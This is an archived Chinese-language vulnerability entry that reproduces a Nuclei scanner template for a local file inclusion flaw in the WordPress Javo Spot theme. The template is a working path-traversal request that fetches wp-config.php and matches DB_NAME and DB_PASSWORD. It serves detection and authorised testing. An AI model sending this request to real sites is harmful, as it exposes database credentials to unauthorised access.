---
title: 'wp-javospot-lfi: WordPress Javo Spot Premium Theme - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Javo Spot Premium Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-javospot-lfi.yaml
biupoc_url: https://poc.biu.life/ti/PK_lLYJ_Pjhw6_HZKPNKM-UNoVRJD1ijUqzD3pPtmwNjJ-r-EWIQsz9_c4W2MkKqE_2pULZekMcbJIa6LjRi2qZpSEanf-Kd7Q6iP88NFFkt545DZTVCA17Mx1Kb
references:
- https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab/
- https://s4e.io/tools/wordpress-javo-spot-premium-theme-local-file-inclusion
- https://wordpressify.ru/2018/09/javo-themes-spot-lfi-vulnerability/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot
- https://seguridadwp.es/vulnerabilidades-wp/2017/02/javo-spot-javo-spot-3-0-0-directory-traversal-501fb3ba
---

# wp-javospot-lfi: WordPress Javo Spot Premium Theme - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PK_lLYJ_Pjhw6_HZKPNKM-UNoVRJD1ijUqzD3pPtmwNjJ-r-EWIQsz9_c4W2MkKqE_2pULZekMcbJIa6LjRi2qZpSEanf-Kd7Q6iP88NFFkt545DZTVCA17Mx1Kb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Javo Spot Premium Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Javo Spot Premium Theme is vulnerable to local file inclusion that allows remote unauthenticated attackers access to locally stored file and return their content.

## PoC

```yaml
id: wp-javospot-lfi

info:
  name: WordPress Javo Spot Premium Theme - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Javo Spot Premium Theme is vulnerable to local file inclusion that allows remote unauthenticated attackers access to locally stored file and return their content.
  reference:
    - https://codeseekah.com/2017/02/09/javo-themes-spot-lfi-vulnerability/
    - https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab
    - https://themeforest.net/item/javo-spot-multi-purpose-directory-wordpress-theme/13198068
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wordpress,wp-theme,lfi,wp,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-admin/admin-ajax.php?jvfrm_spot_get_json&fn=../../wp-config.php&callback=jQuery'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009018aa4a8533318f97b9c211db003abf8ab5ecc6e1129a86480b852752ebfae4022100c30ddb0412ed93fe1293c3f0d355f3b2326fe13007bdf29cd0c8f7ac1a3fbdb3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-javospot-lfi-wordpress-javo-spot-premium-theme-local-file-inclusion.yaml`](../../pocs/2025/2025_wp-javospot-lfi-wordpress-javo-spot-premium-theme-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-javospot-lfi.yaml
- https://wpscan.com/vulnerability/2d465fc4-d4fa-43bb-9c0d-71dcc3ee4eab/
- https://s4e.io/tools/wordpress-javo-spot-premium-theme-local-file-inclusion
- https://wordpressify.ru/2018/09/javo-themes-spot-lfi-vulnerability/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/javo-spot
- https://seguridadwp.es/vulnerabilidades-wp/2017/02/javo-spot-javo-spot-3-0-0-directory-traversal-501fb3ba
